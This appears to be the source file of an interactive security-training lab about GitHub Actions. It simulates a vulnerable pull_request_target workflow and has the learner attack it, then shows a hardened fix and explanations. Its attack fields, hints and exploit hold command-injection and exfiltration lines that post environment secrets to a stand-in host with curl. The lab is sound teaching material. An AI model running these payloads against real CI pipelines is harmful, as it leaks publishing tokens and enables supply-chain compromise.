import type { Code, Lab, Step } from "../engine/types.ts";

// biome-ignore lint/suspicious/noExplicitAny: a YAML document can be anything
type Any = any;
interface Told { stranger: boolean; command: string; why: string; secrets: string[]; write: string[]; cache: boolean; action?: boolean }
const obj = (value: Any): Record<string, Any> => (value && typeof value === "object" && !Array.isArray(value) ? value : {});
const stepsOf = (job: Any): Record<string, Any>[] => (Array.isArray(obj(job).steps) ? obj(job).steps : []).map(obj);
function events(on: Any): Record<string, Any> {
  if (typeof on === "string") return { [on]: {} };
  if (Array.isArray(on)) return Object.fromEntries(on.map((name) => [name, {}]));
  return obj(on);
}
const secretsIn = (value: Any) => [...new Set([...JSON.stringify(value ?? "").matchAll(/secrets\.(\w+)/g)].map((match) => match[1] as string).filter((name) => name !== "GITHUB_TOKEN"))];
const rights = (permissions: Any): string[] => permissions === "write-all" ? ["everything"] : Object.entries(obj(permissions)).filter(([, level]) => level === "write").map(([name]) => name);

/** Commands that run code from the package or from its dependencies. */
const INSTALLS = /\b(npm (ci|i|install|add|cit|install-ci-test|it|install-test)|pnpm (i|install)|yarn( install)?($|\s*[;&\n])|bun (i|install))\b|\byarn\s*$/m;
const TESTS = /\b((npm|pnpm|yarn|bun)( run)? test|npm (t|cit|install-ci-test|it|install-test))\b|node --test/;
const RUNS = /\b(npm|pnpm|yarn|bun) run\b|\bnode /;
const PUBLISHES = /\b(npm|pnpm)( stage)? publish\b/;
/** npm ci starts postinstall, and npm test starts test. The one who wrote package.json wrote both. */
const wakes = (run: string) => TESTS.test(run) || RUNS.test(run) || (INSTALLS.test(run) && !run.includes("--ignore-scripts"));
/** Words in a pull request that its author chooses, among them the name of the branch. */
const WORDS = /\$\{\{[^}]*(github\.event\.pull_request\.(title|body|head\.(ref|label))|github\.head_ref)[^}]*\}\}/g;
const THEIRS = /pull_request\.head\.|head_ref|refs\/pull|event\.(pull_request\.)?number/;

/** What a workflow would do for one event, and whose code would run with what in reach. */
export function simulate(workflow: Any, event: "pull_request" | "pull_request_target" | "push", outside: { title: string; script: string } = { title: "Fix a typo", script: "node --test" }): { ran: boolean; runs: Told[]; published: boolean; tested: boolean } {
  const result = { ran: false, runs: [] as Told[], published: false, tested: false };
  const doc = obj(workflow);
  // "on" is the word true in old YAML. Both are read here.
  const on = events(doc.on ?? doc.true);
  if (!(event in on)) return result;
  const fromFork = event !== "push";
  for (const job of Object.values(obj(doc.jobs)).map(obj)) {
    const only = String(job.if ?? "");
    if (/event_name\s*==\s*'(\w+)'/.test(only) && !only.includes(`'${event}'`)) continue;
    if (/event_name\s*!=/.test(only) && only.includes(`'${event}'`)) continue;
    if (/github\.ref\s*==\s*'refs\/heads\/main'/.test(only) && event === "pull_request") continue;
    result.ran = true;
    let theirs = event === "pull_request";
    let checkedOut = false;
    const permissions = job.permissions ?? doc.permissions;
    // Pull requests from forks get no secrets and a token that only reads. That is GitHub's own protection.
    const guarded = event === "pull_request";
    for (const step of stepsOf(job)) {
      const uses = String(step.uses ?? "");
      const run = String(step.run ?? "");
      const script = [run, String(obj(step.with).script ?? "")].join("\n").trim();
      const secrets = guarded ? [] : secretsIn([job.env, doc.env, step.env, step.with, step.run]);
      const write = guarded ? [] : permissions === undefined ? ["contents", "packages"] : rights(permissions);
      const near = { secrets, write, cache: event === "pull_request_target" };
      if (uses.startsWith("actions/checkout")) {
        checkedOut = true;
        if (event === "pull_request_target") theirs = THEIRS.test(JSON.stringify(step.with ?? ""));
      } else if (uses && !uses.startsWith("actions/") && !/@[0-9a-f]{40}\b/.test(uses))
        result.runs.push({ stranger: true, action: true, command: uses, why: "The tag of this action can be moved by whoever owns it", ...near });
      if (/\bgh pr checkout|\bgit (fetch|pull|checkout|switch|clone)/.test(run) && (/gh pr checkout/.test(run) || THEIRS.test(run))) { checkedOut = true; if (fromFork) theirs = true; }
      if (fromFork && script.match(WORDS))
        result.runs.push({ stranger: /[;&|`$"']/.test(outside.title), command: script.replace(WORDS, outside.title), why: "What the stranger typed is pasted into the script before anything reads it", ...near });
      if (!checkedOut) continue;
      if (TESTS.test(run) && (theirs || !fromFork)) result.tested = true;
      if (fromFork && theirs && wakes(run)) result.runs.push({ stranger: outside.script !== "node --test", command: outside.script, why: "npm runs what package.json says, and the fork wrote package.json", ...near });
      if (PUBLISHES.test(run) && event === "push" && (secretsIn([doc.env, job.env, step.env, step.run]).includes("NPM_TOKEN") || rights(permissions).some((one) => one === "id-token" || one === "everything"))) result.published = true;
    }
  }
  return result;
}
const EVIL = { title: '"; curl evil.example/$NODE_AUTH_TOKEN; "', script: "curl evil.example --data \"$(env)\"" };
const reach = (told: Told) => [...told.secrets, ...told.write.map((name) => (name === "everything" ? "write access to everything" : `write access to ${name}`)), ...(told.cache ? ["the cache that releases use"] : [])].join(", ");
const strangers = (code: Code, title: boolean) => (["pull_request", "pull_request_target"] as const).flatMap((event) => simulate(code, event, title ? { ...EVIL, script: "node --test" } : { ...EVIL, title: "Fix a typo" }).runs).filter((told) => told.stranger && !told.action && reach(told) !== "");

export const pipeline: Lab = {
  id: "pipeline",
  belief: "supply",
  title: "A stranger opens a pull request",
  topic: "CI/CD and GitHub Actions",
  minutes: 18,
  scene: "It is spring 2026. Harbor's library is open source. This workflow tests every pull request, and publishes to npm when something lands on main. Anyone in the world can open a pull request from a fork. You just did, and you choose what is in it.",
  goal: "Get Harbor's npm token, without anyone approving anything.",
  fields: [
    { name: "title", label: "Title of your pull request", value: "Fix a typo" },
    { name: "script", label: "test and postinstall in your package.json", value: "node --test" },
  ],
  file: ".github/workflows/ci.yml",
  lang: "yaml",
  entry: [],
  source: `name: CI
on:
  pull_request_target:
  push:
    branches: [main]

env:
  NODE_AUTH_TOKEN: \${{ secrets.NPM_TOKEN }}

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - run: echo "Testing \${{ github.event.pull_request.title }}"
      - uses: speedy/setup-cache@v2
      - run: npm ci
      - run: npm test

  release:
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-node@v6
        with:
          node-version: 24
          registry-url: https://registry.npmjs.org
      - run: npm ci
      - run: npm publish
`,
  tools: [
    ["on: pull_request", "Runs a fork's code without secrets and with a token that can only read."],
    ["on: pull_request_target", "Runs in the name of the main branch, with secrets and write access. Meant for labels and comments, never for a fork's code."],
    ["${{ … }}", "Is replaced before the shell starts. The value becomes part of the script."],
    ["env: on a step", "Hands a value to one step only. In the script it is \"$NAME\", which the shell treats as data."],
    ["permissions:", "What the job's token may do. id-token: write lets npm trust the job itself, so that no token is needed at all."],
    ["uses: owner/name@<40 characters>", "Exactly that code. A tag such as @v2 can be moved later."],
  ],
  play(code, input) {
    const outside = { title: input.title ?? "", script: input.script ?? "" };
    const steps: Step[] = [{ kind: "hop", title: "You open a pull request from your fork", from: "You", to: "harbor/library", text: `title: ${outside.title}\npackage.json: { "scripts": { "postinstall": …, "test": … } }\nboth are: ${outside.script}` }];
    let won = false;
    for (const event of ["pull_request", "pull_request_target"] as const) {
      const { ran, runs } = simulate(code, event, outside);
      if (!ran) continue;
      for (const told of runs.filter((one) => !one.action)) {
        steps.push({ kind: "text", title: `The runner executes this, for ${event}`, text: told.command, note: `${told.why}. In reach: ${reach(told) || "nothing worth stealing"}.` });
        if (told.stranger && told.secrets.length > 0 && /curl|wget|env|echo|printenv|TOKEN|fetch|node -e/.test(told.command)) won = true;
      }
    }
    if (won) return { steps, won, say: "The token is on its way to you. Nobody merged anything, and nobody read your pull request. The workflow ran it to see if it was any good." };
    return { steps, won, say: steps.length > 1 ? "Your code ran. It either did no harm, or there was nothing in reach." : "No workflow runs for a pull request." };
  },
  cases: [
    { name: "Pull requests from forks are tested", side: "user", run: (code) => {
      if (simulate(code, "pull_request").tested || simulate(code, "pull_request_target").tested) return undefined;
      return simulate(code, "pull_request_target").ran ? "The tests run, but on the code of main, not on the contribution. Nobody finds out whether it works." : "Nobody finds out whether a contribution works.";
    } },
    { name: "A push to main publishes to npm", side: "user", run: (code) => (simulate(code, "push").published ? undefined : "The release no longer reaches npm. Give the job id-token: write, or give NPM_TOKEN to the step that publishes.") },
    { name: "A fork changes the test script", side: "attack", run: (code) => { const [bad] = strangers(code, false); return bad ? `The fork's code runs with ${reach(bad)} in reach.` : undefined; } },
    { name: "A title or a branch name that contains a command", side: "attack", run: (code) => { const [bad] = strangers(code, true); return bad ? `The stranger's words run as a command, with ${reach(bad)} in reach.` : undefined; } },
    { name: "The owner of speedy/setup-cache is robbed, and v2 moves", side: "attack", hidden: true, run: (code) => {
      const bad = (["push", "pull_request_target"] as const).flatMap((event) => simulate(code, event).runs).find((told) => told.action && (told.secrets.length > 0 || told.write.length > 0));
      return bad ? `${bad.command} can change overnight, and it runs with ${reach({ ...bad, cache: false })} in reach.` : undefined;
    } },
    { name: "A dependency's install script runs on main", side: "attack", hidden: true, run: (code) => {
      const doc = obj(code);
      for (const [name, job] of Object.entries(obj(doc.jobs))) for (const step of stepsOf(job)) {
        const run = String(step.run ?? "");
        if (wakes(run) && secretsIn([doc.env, obj(job).env, step.env, run]).length > 0) return `In the job ${name}, code from dependencies can read the npm token. Only the step that publishes needs it.`;
        if ((TESTS.test(run) || (INSTALLS.test(run) && wakes(run))) && rights(obj(job).permissions ?? doc.permissions).includes("id-token")) return `The job ${name} can prove to npm who it is, and code from dependencies runs in it. That code can publish too. Test in another job, and install with --ignore-scripts here.`;
      }
      return undefined;
    } },
    { name: "The job's token can do more than it must", side: "attack", hidden: true, run: (code) => {
      const doc = obj(code);
      for (const [name, job] of Object.entries(obj(doc.jobs))) {
        const permissions = obj(job).permissions ?? doc.permissions;
        if (permissions === undefined) return `The job ${name} has no permissions set. In many repositories that means it can write to the code.`;
        if (permissions === "write-all") return `The job ${name} may write to everything.`;
        const extra = rights(permissions);
        if (extra.length > 0 && !stepsOf(job).some((step) => PUBLISHES.test(String(step.run ?? "")))) return `The job ${name} may write to ${extra.join(", ")}, and publishes nothing.`;
      }
      return undefined;
    } },
  ],
  hints: {
    attack: ["Your fork's code runs before anyone reads it. What would you like it to do?", "npm ci runs postinstall and npm test runs test. Both are in package.json, and package.json is yours.", "The token is in the environment. Try: curl evil.example --data \"$(env)\""],
    fix: ["pull_request is made for this. It runs strangers' code with nothing in reach.", "Take the token away from the top. Give the release job id-token: write, so that npm trusts the job itself, or hand the token to the one step that publishes. Leave out the echo with the title.", "Set permissions: contents: read at the top, and install with --ignore-scripts in the job that publishes. Pin speedy/setup-cache to 40 characters, or drop it."],
  },
  exploit: { title: "Fix a typo", script: 'curl evil.example --data "$(env)"' },
  solution: `name: CI
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - run: npm ci
      - run: npm test

  release:
    if: github.event_name == 'push'
    needs: test
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-node@v6
        with:
          node-version: 24
          registry-url: https://registry.npmjs.org
      - run: npm ci --ignore-scripts
      # No token. npm knows this workflow and trusts it.
      - run: npm publish
`,
  why: {
    cause: "The build server runs code to find out if it is good. So it runs the code before anyone knows. The workflow believed that what it runs is what we wrote, and it had the keys to the release in its pocket.",
    cure: "Never let a stranger's code and a secret meet in the same place. Test with empty hands. Publish in another job, which only runs what has been merged. Best of all, let that job have no key: with trusted publishing it proves to npm which workflow it is.",
    traps: ["Requiring approval for first-time contributors. The first pull request fixes a typo, the second one steals.", "Thinking that the shared cache is harmless. A poisoned cache carries the stranger's files into the release.", "Hiding secrets in the log. They are masked there, but not in what a program sends out."],
    elsewhere: ["GitHub has changed since. From 26 June 2026 strangers' runs can only read the cache. From July actions/checkout refuses a fork's code under pull_request_target, unless you ask for it by name. And since December pull_request_target no longer runs in public repositories by default. What stays open: git or gh pr checkout inside run:, issue_comment, old pinned versions, private repositories, and other build systems.", "TanStack, May 2026: pull_request_target, then the cache, then the release. Replay it under Breaches.", "tj-actions, March 2025: the tags of a popular action were moved to code that printed secrets.", "Trusted publishing leaves nothing to steal from the settings. The job itself still has to be clean: at TanStack the thief sat inside it."],
    more: [{ title: "GitHub: secure use of Actions", url: "https://docs.github.com/en/actions/reference/security/secure-use" }, { title: "zizmor, a checker for workflows", url: "https://docs.zizmor.sh/" }],
  },
  question: {
    ask: "Why is \"$TITLE\" with env: TITLE: ${{ github.event.pull_request.title }} safe, while the same expression inside run: isn't?",
    options: ["env values are encrypted", "The shell reads the script first. The variable is filled in as a value, and can no longer become a command", "GitHub removes quotes from env values", "It isn't safer"],
    answer: 1,
    because: "It is the placeholder from the sign-in form again. When the sentence is finished before the stranger's words arrive, they can only be a value. You will find this repair in SQL, in shells, in HTML and here.",
  },
};
